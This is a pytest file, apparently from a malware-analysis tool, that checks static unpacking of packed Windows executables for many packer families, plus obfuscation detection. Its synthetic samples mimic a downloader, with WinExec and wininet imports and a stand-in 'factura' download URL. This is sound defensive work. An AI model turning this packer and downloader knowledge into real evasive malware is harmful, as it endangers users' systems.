    # (the names come from their hashes)
    assert [(e.dll, [i.name or i.ordinal for i in e.imports]) for e in pe.DIRECTORY_ENTRY_IMPORT] == [
        (b"kernel32.dll", [b"CreateFileA", b"WriteFile", b"WinExec"]), (b"wininet.dll", [b"InternetOpenA", b"InternetReadFile", 17])]
    assert pe.OPTIONAL_HEADER.AddressOfEntryPoint == 0x1230 and pe.get_data(0x1230, 3) == b"\x55\x8b\xec"
    assert pe.get_data(0x1300, 5) == b"\xe8" + (0x2B).to_bytes(4, "little")
    assert b"http://cdn-update.example.net/factura-2026-0193.bin" in new and not rlpack.detect(pe)
    assert not unpack.heuristics(new, pe) and not unpack.no_static_hits(pe, new)
    rnd = random.Random(19)
    for i in range(200):                                   # damaged: a reason, never another exception
        bad = bytearray(good)
        for _ in range(1 + i % 4):
            bad[rnd.randrange(0x200, len(bad))] ^= 1 << rnd.randrange(8)
        if i % 10 == 0:
            del bad[rnd.randrange(0x400, len(bad)):]
        try:
            rlpack.unpack(bytes(bad), pefile.PE(data=bytes(bad), fast_load=True))
        except (rlpack.Unreadable, pefile.PEFormatError):
            pass
    # without two names giving the same hash
    assert len(rlpack._names()) == sum(len((_P(rlpack.__file__).with_name(f)).read_bytes().split()) for f in ("winapi_names.txt", "winapi_more.txt"))


def test_nspack_is_unpacked_without_running_it(tmp_path) -> None:  # noqa: ANN001
    import random
    import sys as _s
    from pathlib import Path as _P

    import pefile

    from docutracex.parsers import nspack
    _s.path.insert(0, str(_P(__file__).resolve().parents[1] / "scripts"))
    import make_samples as ms
    rnd = random.Random(23)
    for sections in (False, True):                         # the program in one block, or in one for each section
        good = ms.nspack_exe(sections=sections)
        src = tmp_path / f"factura{sections}.exe"
        src.write_bytes(good)
        rec = unpack.process(src, good, pefile.PE(data=good, fast_load=True), tmp_path / f"o{sections}", use_die=False)
        assert (rec["status"], rec["family"], rec["no_static"]) == ("unpacked", "nspack", []), rec
        ((path, _name),) = rec["_files"]
        new = _P(path).read_bytes()
        pe = pefile.PE(data=new)
        assert [(e.dll, [i.name or i.ordinal for i in e.imports]) for e in pe.DIRECTORY_ENTRY_IMPORT] == [
            (b"kernel32.dll", [b"CreateFileA", b"WriteFile", b"WinExec"]), (b"wininet.dll", [b"InternetOpenA", b"InternetReadFile", 17])]
        assert pe.OPTIONAL_HEADER.AddressOfEntryPoint == 0x1230 and pe.get_data(0x1230, 3) == b"\x55\x8b\xec"
        assert pe.get_data(0x1300, 5) == b"\xe8" + (0x2B).to_bytes(4, "little")
        assert b"http://cdn-update.example.net/factura-2026-0194.bin" in new and not nspack.detect(pe)
        assert not unpack.heuristics(new, pe) and not unpack.no_static_hits(pe, new)
        for i in range(150):                               # damaged: a reason, never another exception
            bad = bytearray(good)
            for _ in range(1 + i % 4):
                bad[rnd.randrange(0x400, len(bad))] ^= 1 << rnd.randrange(8)
            if i % 10 == 0:
                del bad[rnd.randrange(0x400, len(bad)):]
            try:
                nspack.unpack(bytes(bad), pefile.PE(data=bytes(bad), fast_load=True))
            except (nspack.Unreadable, pefile.PEFormatError):
                pass


def test_petite_is_unpacked_without_running_it(tmp_path) -> None:  # noqa: ANN001
    import random
    import sys as _s
    from pathlib import Path as _P

    import pefile

    from docutracex.parsers import petite
    _s.path.insert(0, str(_P(__file__).resolve().parents[1] / "scripts"))
    import make_samples as ms
    rnd = random.Random(29)
    for four in (False, True):
        good = ms.petite_exe(four=four)
        src = tmp_path / f"factura{four}.exe"
        src.write_bytes(good)
        rec = unpack.process(src, good, pefile.PE(data=good, fast_load=True), tmp_path / f"o{four}", use_die=False)
        assert (rec["status"], rec["family"], rec["no_static"]) == ("unpacked", "petite", []), rec
        ((path, _name),) = rec["_files"]
        new = _P(path).read_bytes()
        pe = pefile.PE(data=new)
        assert [(e.dll, [i.name or i.ordinal for i in e.imports]) for e in pe.DIRECTORY_ENTRY_IMPORT] == [
            (b"kernel32.dll", [b"CreateFileA", b"WriteFile", b"WinExec"]), (b"wininet.dll", [b"InternetOpenA", b"InternetReadFile", 17])]
        assert pe.OPTIONAL_HEADER.AddressOfEntryPoint == 0x1230 and pe.get_data(0x1230, 3) == b"\x55\x8b\xec"
        assert pe.get_data(0x1300, 5) == b"\xe8" + (0x2B).to_bytes(4, "little")
        assert not four or pe.get_data(0x1320, 5) == b"\x68" + (0x402000).to_bytes(4, "little")
        assert b"http://cdn-update.example.net/factura-2026-0195.bin" in new and not petite.detect(pe)
        assert not unpack.heuristics(new, pe) and not unpack.no_static_hits(pe, new)
        for i in range(150):                               # damaged: a reason, never another exception
            bad = bytearray(good)
            for _ in range(1 + i % 4):
                bad[rnd.randrange(0x400, len(bad))] ^= 1 << rnd.randrange(8)
            if i % 10 == 0:
                del bad[rnd.randrange(0x400, len(bad)):]
            try:
                petite.unpack(bytes(bad), pefile.PE(data=bytes(bad), fast_load=True))
            except (petite.Unreadable, pefile.PEFormatError):
                pass
    # what follows the program is kept after the one recovered
    src.write_bytes(good + b"\x5a" * 40)
    rec = unpack.process(src, good + b"\x5a" * 40, pefile.PE(data=good, fast_load=True), tmp_path / "after", use_die=False)
    assert _P(rec["_files"][0][0]).read_bytes() == new + b"\x5a" * 40
    # … but not its signature, though the packer took it out of the directory
    src.write_bytes(good + (48).to_bytes(4, "little") + b"\0\2\2\0" + b"\x30" * 40)
    rec = unpack.process(src, src.read_bytes(), pefile.PE(data=good, fast_load=True), tmp_path / "signed", use_die=False)
    assert _P(rec["_files"][0][0]).read_bytes() == new
    for n in (300, 3000, 20000):
        data = bytes(rnd.randrange(4) for _ in range(n)) + bytes(n) + bytes(rnd.randrange(60) for _ in range(200)) * 3
        assert petite._inflate(ms._petite_deflate(data), len(data)) == data
        assert petite._small(ms._petite_small(data), len(data)) == data


def test_packman_is_unpacked_without_running_it(tmp_path) -> None:  # noqa: ANN001
    import random
    import sys as _s
    from pathlib import Path as _P

    import pefile

    from docutracex.parsers import packman
    _s.path.insert(0, str(_P(__file__).resolve().parents[1] / "scripts"))
    import make_samples as ms
    good = ms.packman_exe()
    src = tmp_path / "factura.exe"
    src.write_bytes(good)
    rec = unpack.process(src, good, pefile.PE(data=good, fast_load=True), tmp_path / "o", use_die=False)
    assert (rec["status"], rec["family"], rec["no_static"]) == ("unpacked", "packman", []), rec
    ((path, _name),) = rec["_files"]
    new = _P(path).read_bytes()
    pe = pefile.PE(data=new)
    assert [(e.dll, [i.name or i.ordinal for i in e.imports]) for e in pe.DIRECTORY_ENTRY_IMPORT] == [
        (b"kernel32.dll", [b"CreateFileA", b"WriteFile", b"WinExec"]), (b"wininet.dll", [b"InternetOpenA", b"InternetReadFile", 17])]
    assert pe.OPTIONAL_HEADER.AddressOfEntryPoint == 0x1230 and pe.get_data(0x1230, 3) == b"\x55\x8b\xec"
    assert pe.get_data(0x1300, 5) == b"\xe8" + (0x2B).to_bytes(4, "little")
    assert b"http://cdn-update.example.net/factura-2026-0196.bin" in new and not packman.detect(pe)
    assert not unpack.heuristics(new, pe) and not unpack.no_static_hits(pe, new)
    rnd = random.Random(30)
    for i in range(200):                                   # damaged: a reason, never another exception
        bad = bytearray(good)
        for _ in range(1 + i % 4):
            bad[rnd.randrange(0x200, len(bad))] ^= 1 << rnd.randrange(8)
        if i % 10 == 0:
            del bad[rnd.randrange(0x200, len(bad)):]
        try:
            packman.unpack(bytes(bad), pefile.PE(data=bytes(bad), fast_load=True))
        except (packman.Unreadable, pefile.PEFormatError):
            pass


def test_winupack_is_unpacked_without_running_it(tmp_path) -> None:  # noqa: ANN001
    import random
    import sys as _s
    from pathlib import Path as _P

    import pefile

    from docutracex.parsers import winupack
    _s.path.insert(0, str(_P(__file__).resolve().parents[1] / "scripts"))
    import make_samples as ms
    rnd = random.Random(31)
    for moved in (False, True):
        good = ms.winupack_exe(moved=moved)
        src = tmp_path / f"factura{moved}.exe"
        src.write_bytes(good)
        rec = unpack.process(src, good, pefile.PE(data=good, fast_load=True), tmp_path / f"o{moved}", use_die=False)
        assert (rec["status"], rec["family"], rec["no_static"]) == ("unpacked", "winupack", []), rec
        ((path, _name),) = rec["_files"]
        new = _P(path).read_bytes()
        pe = pefile.PE(data=new)
        assert [(e.dll, [i.name or i.ordinal for i in e.imports]) for e in pe.DIRECTORY_ENTRY_IMPORT] == [
            (b"kernel32.dll", [b"CreateFileA", b"WriteFile", b"WinExec"]), (b"wininet.dll", [b"InternetOpenA", b"InternetReadFile", 17])]
        assert pe.OPTIONAL_HEADER.AddressOfEntryPoint == 0x1230 and pe.get_data(0x1230, 3) == b"\x55\x8b\xec"
        assert pe.get_data(0x1300, 5) == b"\xe8" + (0x2B).to_bytes(4, "little")
        assert b"http://cdn-update.example.net/factura-2026-0197.bin" in new and not winupack.detect(pe)
        assert not unpack.heuristics(new, pe) and not unpack.no_static_hits(pe, new)
        for i in range(150):                               # damaged: a reason, never another exception
            bad = bytearray(good)
            for _ in range(1 + i % 4):
                bad[rnd.randrange(0x90, len(bad))] ^= 1 << rnd.randrange(8)
            if i % 10 == 0:
                del bad[rnd.randrange(0x90, len(bad)):]
            try:
                winupack.unpack(bytes(bad), pefile.PE(data=bytes(bad), fast_load=True))
            except (winupack.Unreadable, pefile.PEFormatError):
                pass
    # an import list that the packer itself broke: the names are left where they are
    good = ms.winupack_exe(moved=True)
    table = good.index((0x403BFF).to_bytes(4, "little"))
    odd = good[:table] + (0x402BFF).to_bytes(4, "little") + good[table + 4:]
    got = winupack.unpack(odd, pefile.PE(data=odd, fast_load=True))
    assert not got["imports"] and b"InternetReadFile" in got["data"]


def test_bero_is_unpacked_without_running_it(tmp_path) -> None:  # noqa: ANN001
    import random
    import sys as _s
    from pathlib import Path as _P

    import pefile

    from docutracex.parsers import bero
    _s.path.insert(0, str(_P(__file__).resolve().parents[1] / "scripts"))
    import make_samples as ms
    good = ms.bero_exe()
    src = tmp_path / "factura.exe"
    src.write_bytes(good)
    rec = unpack.process(src, good, pefile.PE(data=good, fast_load=True), tmp_path / "o", use_die=False)
    assert (rec["status"], rec["family"], rec["no_static"]) == ("unpacked", "bero", []), rec
    ((path, _name),) = rec["_files"]
    new = _P(path).read_bytes()
    pe = pefile.PE(data=new)
    assert [(e.dll, [i.name or i.ordinal for i in e.imports]) for e in pe.DIRECTORY_ENTRY_IMPORT] == [
        (b"kernel32.dll", [b"CreateFileA", b"WriteFile", b"WinExec"]), (b"wininet.dll", [b"InternetOpenA", b"InternetReadFile", 17])]
    assert pe.OPTIONAL_HEADER.AddressOfEntryPoint == 0x1230 and pe.get_data(0x1230, 3) == b"\x55\x8b\xec"
    assert pe.get_data(0x1300, 5) == b"\xe8" + (0x2B).to_bytes(4, "little")
    assert pe.get_data(0x1320, 6) == b"\x0f\x84" + (0x10).to_bytes(4, "little")
    assert b"http://cdn-update.example.net/factura-2026-0198.bin" in new and not bero.detect(pe)
    assert not unpack.heuristics(new, pe) and not unpack.no_static_hits(pe, new)
    rnd = random.Random(32)
    for i in range(200):                                   # damaged: a reason, never another exception
        bad = bytearray(good)
        for _ in range(1 + i % 4):
            bad[rnd.randrange(0x200, len(bad))] ^= 1 << rnd.randrange(8)
        if i % 10 == 0:
            del bad[rnd.randrange(0x200, len(bad)):]
        try:
            bero.unpack(bytes(bad), pefile.PE(data=bytes(bad), fast_load=True))
        except (bero.Unreadable, pefile.PEFormatError):
            pass


def test_jdpack_is_unpacked_without_running_it(tmp_path) -> None:  # noqa: ANN001
    import random
    import sys as _s
    from pathlib import Path as _P

    import pefile

    from docutracex.parsers import jdpack
    _s.path.insert(0, str(_P(__file__).resolve().parents[1] / "scripts"))
    import make_samples as ms
    good = ms.jdpack_exe()
    src = tmp_path / "factura.exe"
    src.write_bytes(good)
    rec = unpack.process(src, good, pefile.PE(data=good, fast_load=True), tmp_path / "o", use_die=False)
    assert (rec["status"], rec["family"], rec["no_static"]) == ("unpacked", "jdpack", []), rec
    ((path, _name),) = rec["_files"]
    new = _P(path).read_bytes()
    pe = pefile.PE(data=new)
    assert [(e.dll, [i.name or i.ordinal for i in e.imports]) for e in pe.DIRECTORY_ENTRY_IMPORT] == [
        (b"kernel32.dll", [b"CreateFileA", b"WriteFile", b"WinExec"]), (b"wininet.dll", [b"InternetOpenA", b"InternetReadFile", 17])]
    assert pe.OPTIONAL_HEADER.AddressOfEntryPoint == 0x1230 and pe.get_data(0x1230, 3) == b"\x55\x8b\xec"
    assert pe.get_data(0x1300, 5) == b"\xe8" + (0x2B).to_bytes(4, "little")
    assert b"http://cdn-update.example.net/factura-2026-0200.bin" in new and not jdpack.detect(pe)
    assert not unpack.heuristics(new, pe) and not unpack.no_static_hits(pe, new)
    rnd = random.Random(33)
    for i in range(200):                                   # damaged: a reason, never another exception
        bad = bytearray(good)
        for _ in range(1 + i % 4):
            bad[rnd.randrange(0x200, len(bad))] ^= 1 << rnd.randrange(8)
        if i % 10 == 0:
            del bad[rnd.randrange(0x200, len(bad)):]
        try:
            jdpack.unpack(bytes(bad), pefile.PE(data=bytes(bad), fast_load=True))
        except (jdpack.Unreadable, pefile.PEFormatError):
            pass


def _packed_well(good: bytes, family: str, reader, tmp_path) -> None:  # noqa: ANN001
    """The inert program of the samples comes out whole; damaged, it gives a reason and never another exception."""
    import random
    from pathlib import Path as _P

    import pefile
    src = tmp_path / "factura.exe"
    src.write_bytes(good)
    rec = unpack.process(src, good, pefile.PE(data=good, fast_load=True), tmp_path / "o", use_die=False)
    assert (rec["status"], rec["family"], rec["no_static"]) == ("unpacked", family, []), rec
    ((path, _name),) = rec["_files"]
    new = _P(path).read_bytes()
    pe = pefile.PE(data=new)
    assert [(e.dll, [i.name or i.ordinal for i in e.imports]) for e in pe.DIRECTORY_ENTRY_IMPORT] == [
        (b"kernel32.dll", [b"CreateFileA", b"WriteFile", b"WinExec"]), (b"wininet.dll", [b"InternetOpenA", b"InternetReadFile", 17])]
    assert pe.OPTIONAL_HEADER.AddressOfEntryPoint == 0x1230 and pe.get_data(0x1230, 3) == b"\x55\x8b\xec" and pe.get_data(0x1300, 5) == b"\xe8\x2b\0\0\0"
    assert b"http://cdn-update.example.net/factura-2026-02" in new and b"facturas.example.net" in new and not reader.detect(pe)
    assert not unpack.heuristics(new, pe) and not unpack.no_static_hits(pe, new)
    rnd = random.Random(33)
    for i in range(200):
        bad = bytearray(good)
        for _ in range(1 + i % 4):
            bad[rnd.randrange(0x200, len(bad))] ^= 1 << rnd.randrange(8)
        if i % 10 == 0:
            del bad[rnd.randrange(0x200, len(bad)):]
        try:
            reader.unpack(bytes(bad), pefile.PE(data=bytes(bad), fast_load=True))
        except (reader.Unreadable, pefile.PEFormatError):
            pass


def test_yodas_crypter_is_opened_without_running_it(tmp_path) -> None:  # noqa: ANN001
    from docutracex.parsers import yoda
    _packed_well(ms.yoda_exe(), "yoda", yoda, tmp_path)


@pytest.mark.parametrize("best", [False, True])
def test_exe32pack_is_unpacked_without_running_it(tmp_path, best: bool) -> None:  # noqa: ANN001
    from docutracex.parsers import exe32pack
    _packed_well(ms.exe32pack_exe(best), "exe32pack", exe32pack, tmp_path)


def test_eronana_packer_is_unpacked_without_running_it(tmp_path) -> None:  # noqa: ANN001
    from docutracex.parsers import eronana
    _packed_well(ms.eronana_exe(), "eronana", eronana, tmp_path)


def test_expressor_is_unpacked_without_running_it(tmp_path) -> None:  # noqa: ANN001
    import pefile

    from docutracex.parsers import expressor
    good = ms.expressor_exe()
    _packed_well(good, "expressor", expressor, tmp_path)
    solid = bytearray(good)                                    # (its sections packed as one: it says so)
    solid[solid.index(b"-table-") + 7 + 0x98] = 1
    with pytest.raises(expressor.Unreadable, match="packed as one"):
        expressor.unpack(bytes(solid), pefile.PE(data=bytes(solid), fast_load=True))


def test_packers_only_named(tmp_path, monkeypatch) -> None:  # noqa: ANN001
    import sys as _s
    from pathlib import Path as _P

    import pefile

    from docutracex.parsers import packer_names
    _s.path.insert(0, str(_P(__file__).resolve().parents[1] / "scripts"))
    import make_samples as ms
    assert set(ms.PACKER_STARTS) == {n for n, _rx in packer_names._STARTS}
    for name in ms.PACKER_STARTS:
        blob = ms.packer_start_exe(name)
        pe = pefile.PE(data=blob, fast_load=True)
        assert unpack.no_static_hits(pe, blob) == [name] and not unpack.heuristics(blob, pe), name   # (nor UPX, whose shape it has)
        src = tmp_path / "factura.exe"
        src.write_bytes(blob)
        rec = unpack.process(src, blob, pe, tmp_path / "o", use_die=False)
        assert rec["status"] == "no_static" and name in rec["findings"][0]["detail"], rec
    monkeypatch.setattr(unpack, "run_die", lambda _p: {"status": "ok"})
    monkeypatch.setattr(unpack, "die_families", lambda _d: ([], ["Molebox(2.x)"]))      # (another name for it)
    blob = ms.packer_start_exe()
    pe = pefile.PE(data=blob, fast_load=True)
    assert unpack.process(src, blob, pe, tmp_path / "o", use_die=True)["no_static"] == ["MoleBox"]
    other = blob[:0x200] + b"\x90" * 64 + blob[0x240:]                 # the same file with another start: it is UPX's shape
    pe = pefile.PE(data=other, fast_load=True)
    assert packer_names.named(pe) is None and [h["family"] for h in unpack.heuristics(other, pe)] == ["upx"]


def test_enigma_virtual_box_is_not_enigma_protector() -> None:
    from pathlib import Path as _P

    import pefile
    blob = (_P(__file__).resolve().parents[1] / "samples" / "windows-pe" / "sample_evb_packed.exe").read_bytes()
    pe = pefile.PE(data=blob, fast_load=True)
    assert [h["family"] for h in unpack.heuristics(blob, pe)] == ["evb"] and unpack.no_static_hits(pe, blob) == []
    alone = blob.replace(b"EVB\0", b"EVX\0")
    assert unpack.no_static_hits(pefile.PE(data=alone, fast_load=True), alone) == ["Enigma Protector"]


def test_ent8_is_opened_without_running_it(tmp_path) -> None:  # noqa: ANN001
    """The program inside comes out with its strings, its real imports and its code, in every variant of the format;
    the result is no longer taken for a protected file, and a damaged one gives a reason, never an exception."""
    import random
    import sys as _s
    from pathlib import Path as _P

    import pefile

    from docutracex.parsers import ent8
    _s.path.insert(0, str(_P(__file__).resolve().parents[1] / "scripts"))
    import make_samples as ms
    variants = [{"mode": 0}, {"mode": 1, "pad": 0xCC}, {"mode": 2}, {"stored": True}, {"named": False}, {"short": True}, {"mode": 1, "short": True},
                {"bits": 32}, {"bits": 32, "named": False}, {"bits": 32, "short": True}]
    for kw in variants:
        data = ms.ent8_packed_exe(**kw)
        src = tmp_path / "factura.exe"
        src.write_bytes(data)
        out = tmp_path / f"out{variants.index(kw)}"
        rec = unpack.process(src, data, pefile.PE(data=data, fast_load=True), out, use_die=False)
        assert rec["status"] == "unpacked" and rec["family"] == "ent8" and not rec["no_static"], (kw, rec)
        (f,) = [x for x in rec["findings"] if x["rule"] == "pe_protector"]
        assert f["severity"] == "high" and "opened without running it" in f["detail"] and "WriteProcessMemory" in f["evidence"]
        assert [x["rule"] for x in rec["findings"]].count("pe_unpacked") == 1
        texts = rec["ent8"]["strings"]
        assert len(texts) == rec["ent8"]["strings_total"] == 10
        assert {"http://cdn-update.example.net/factura-2026-0187.bin", "Contoso Billing", "192.0.2.187", "id=%s&host=%s"} <= set(texts), texts
        ((path, name),) = rec["_files"]
        assert name == "factura.unpacked.exe"
        new = _P(path).read_bytes()
        pe = pefile.PE(data=new)
        names = [i.name.decode() for e in pe.DIRECTORY_ENTRY_IMPORT for i in e.imports]
        assert names == ["CreateToolhelp32Snapshot", "WriteProcessMemory", "IsDebuggerPresent", "ExitProcess"], (kw, names)
        assert b"texto en claro dentro del tramo cifrado" in new and b"\x90" * 40 + b"\xc3" in new, kw
        assert unpack.ent8(pe) is None and pe.OPTIONAL_HEADER.SizeOfImage % 0x1000 == 0
        if kw.get("bits") != 32:
            assert pe.OPTIONAL_HEADER.AddressOfEntryPoint == pe.sections[-1].VirtualAddress + 0x3000

    # payload after the last section stays; the noise of the layout samples has nothing inside: said, not guessed
    data = ms.ent8_packed_exe() + b"PAYLOAD" * 9
    assert ent8.unpack(data, pefile.PE(data=data, fast_load=True))["data"].endswith(b"PAYLOAD" * 9)
    data = ms.ent8_layout_exe()
    (tmp_path / "n.exe").write_bytes(data)
    rec = unpack.process(tmp_path / "n.exe", data, pefile.PE(data=data, fast_load=True), tmp_path / "n", use_die=False)
    assert rec["status"] == "no_static" and "could not open it" in rec["detail"] and "_files" not in rec, rec

    # masks whose difference ends in many zeros (one file in 8,000) have more candidates: found, within a limit of work
    gen, s0 = (0x9B3D1F01, 0x2F6E2D55, 9), 0x1234A000
    want = next(s for s in range(s0, s0 + (1 << 20)) if (ent8._rol(s * gen[0] + gen[1] & ent8.M, gen[2]) - s) & 0x3FFF == 0x2000)
    s1 = ent8._rol(want * gen[0] + gen[1] & ent8.M, gen[2])
    assert gen in ent8._generators(want, s1, ent8._rol(s1 * gen[0] + gen[1] & ent8.M, gen[2]), [1 << 22])
    with pytest.raises(ent8.Unreadable):
        list(ent8._generators(want, s1, ent8._rol(s1 * gen[0] + gen[1] & ent8.M, gen[2]), [100]))

    # a kernel driver is not encrypted: it is said to be rewritten, and capa / FLOSS run on it
    pe = pefile.PE(data=ms.ent8_layout_exe(), fast_load=True)
    pe.OPTIONAL_HEADER.Subsystem = 1
    pe.set_bytes_at_offset(0x1000, b"\x90" * 0x3000)
    data = bytes(pe.write())
    rec = unpack.process(tmp_path / "n.exe", data, pefile.PE(data=data, fast_load=True), tmp_path / "d", use_die=False)
    assert rec["status"] == "none" and not rec["no_static"], rec
    assert [(f["rule"], "not encrypt" in f["evidence"]) for f in rec["findings"]] == [("pe_code_obfuscated", True)]

    rnd = random.Random(8)
    for bits in (64, 32):
        good = ms.ent8_packed_exe(bits=bits)
        for i in range(60):
            bad = bytearray(good)
            for _ in range(1 + i % 6):
                at = rnd.choice((rnd.randrange(0x1000, len(bad)), 0x7100 + rnd.randrange(0x300), 0x4000 + rnd.randrange(0x1000)))
                bad[at] ^= 1 << rnd.randrange(8)
            if i % 10 == 0:
                del bad[rnd.randrange(0x7000, len(bad)):]
            try:
                ent8.unpack(bytes(bad), pefile.PE(data=bytes(bad), fast_load=True))
            except (ent8.Unreadable, pefile.PEFormatError):
                pass


def test_compiler_level_obfuscation_from_the_code_shape() -> None:
    """No section of their own: flattening + opaque predicates (OLLVM), a bytecode interpreter in the program
    (xVMP) and a binary rewritten after linking (binprotect) are told by the code; clean code shows nothing."""
    import sys as _s
    from pathlib import Path as _P

    import pefile
    _s.path.insert(0, str(_P(__file__).resolve().parents[1] / "scripts"))
    import make_samples as ms

    from docutracex.parsers import codeobf
    want = {"sample_ollvm_style_flattening.exe": {"flattening", "opaque_predicates"},
            "sample_virtualised_interpreter.exe": {"interpreter"},
            "sample_rewritten_after_link.exe": {"rewritten"}}
    for name, data in ms.code_obfuscation_exes().items():
        assert {t["id"] for t in codeobf.scan(data)["techniques"]} == want[name], name
        if name == "sample_virtualised_interpreter.exe":              # where the interpreter is, not only that it is
            (t,) = codeobf.scan(data)["techniques"]
            assert t["functions"] == len(t["entries"]) == 1 and t["entries"][0] >= 0x1000, t
        rec = unpack.process(_P(name), data, pefile.PE(data=data, fast_load=True), None, use_die=False)
        rule = "pe_code_virtualised" if name == "sample_virtualised_interpreter.exe" else "pe_code_obfuscated"
        assert any(f["rule"] == rule for f in rec["findings"]) and rec["status"] == "none", rec
    clean = ms.stripped_pdata_exe()                 # plain clang output with .pdata: nothing
    assert codeobf.scan(clean)["techniques"] == [] and codeobf.scan(b"MZ")["techniques"] == []


def test_enigma_loader_is_emulated_and_the_program_rebuilt(tmp_path: Path) -> None:
    """Enigma Protector (x64) has no static unpacker; its loader runs in speakeasy until the program's first
    instruction, and the image comes back as a PE with the entry point there and a rebuilt import table."""
    pytest.importorskip("speakeasy")
    data = ms.enigma_loader_emulable_exe()
    path = tmp_path / "sample_enigma_loader_emulable.exe"
    path.write_bytes(data)
    pe = pefile.PE(data=data, fast_load=True)
    rec = unpack.process(path, data, pe, None, use_die=False)
    assert rec["status"] == "no_static" and rec["no_static"] == ["Enigma Protector"]     # without an output folder: as before
    rec = unpack.process(path, data, pe, tmp_path / "out", use_die=False)
    assert rec["status"] == "unpacked" and rec["family"] == "enigma" and rec["tool"] == "speakeasy", rec
    assert rec["emulated"]["oep"] == 0x1000 and rec["emulated"]["imports"] == 5
    assert any(f["rule"] == "pe_unpacked" and "by emulation" in f["detail"] for f in rec["findings"])
    assert not any(f["rule"] == "pe_protector" for f in rec["findings"])
    out = pefile.PE(rec["_files"][0][0])
    assert out.OPTIONAL_HEADER.AddressOfEntryPoint == 0x1000
    names = {i.name.decode() for d in out.DIRECTORY_ENTRY_IMPORT for i in d.imports}
    assert {"GetStdHandle", "WriteFile", "ExitProcess"} <= names           # the three the loader resolved
